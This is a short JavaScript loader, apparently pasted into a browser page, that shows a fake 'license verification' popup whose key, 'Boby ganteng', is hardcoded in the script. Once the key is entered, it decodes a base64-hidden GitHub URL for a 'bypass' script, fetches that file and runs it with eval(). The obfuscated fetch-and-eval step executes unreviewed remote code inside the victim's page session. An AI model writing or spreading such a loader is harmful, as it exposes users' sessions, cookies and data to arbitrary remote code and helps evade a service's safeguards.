(function() {
    if (document.getElementById("bypass-popup")) return;

    var div = document.createElement("div");
    div.id = "bypass-popup";
    div.innerHTML = `
        <div style="position: fixed; top: 50%; left: 50%; transform: translate(-50%, -50%); background-color: #121620; color: white; padding: 25px; border-radius: 14px; box-shadow: 0px 10px 25px rgba(0,0,0,0.6); font-family: sans-serif; width: 300px; text-align: center; z-index: 99999; border: 1px solid #232a3d;">
            <h3 style="margin: 0; font-size: 18px;">BOBY GANTENG</h3>
            <p style="margin: 5px 0 20px 0; font-size: 12px; color: #8a8f9d;">License verification</p>
            <input type="text" id="license-key" placeholder="Enter license key" style="width: 90%; padding: 12px; background-color: #1b202e; border: 1px solid #2c354a; border-radius: 8px; color: white; margin-bottom: 12px; text-align: center; outline: none;">
            <button id="btn-verify" style="width: 98%; padding: 12px; background-color: #2563eb; color: white; border: none; border-radius: 8px; cursor: pointer; font-weight: bold;">✓ Verify key</button>
            <a href="https://instagram.com/pajrayy12" target="_blank" style="display: block; width: 90%; margin: 12px auto 0 auto; padding: 11px; background-color: #E1306C; color: white; text-decoration: none; border-radius: 8px; font-size: 14px; font-weight: bold;">📸 Instagram</a>
            <p id="status-text" style="font-size: 13px; color: #8a8f9d; margin-top: 18px;">Ready</p>
        </div>
    `;
    document.body.appendChild(div);

    document.getElementById("btn-verify").onclick = function() {
        var inputUser = document.getElementById("license-key").value;
        var status = document.getElementById("status-text");
        var kunciBenar = "Boby ganteng"; 

        if (inputUser === kunciBenar) {
            status.innerText = "Key Valid! Sukses...";
            status.style.color = "#10b981";
            
            setTimeout(function() {
                document.getElementById("bypass-popup").remove();
                window.BobyGanteng = true;
                var a = ['aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL0J5ZW5uLTE1L2J5cGFzcy1haW5jcmFkL21haW4vcmFtYXNjcmlwdC5qcw=='];
                fetch(atob(a[0]) + '?' + Date.now().toString(36)).then(r => r.text()).then(t => eval(t)).catch(() => alert('Failed'));
            }, 1000);
        } else {
            status.innerText = "Key Salah! Cek Instagram Boby.";
            status.style.color = "#ef4444";
        }
    };
})();
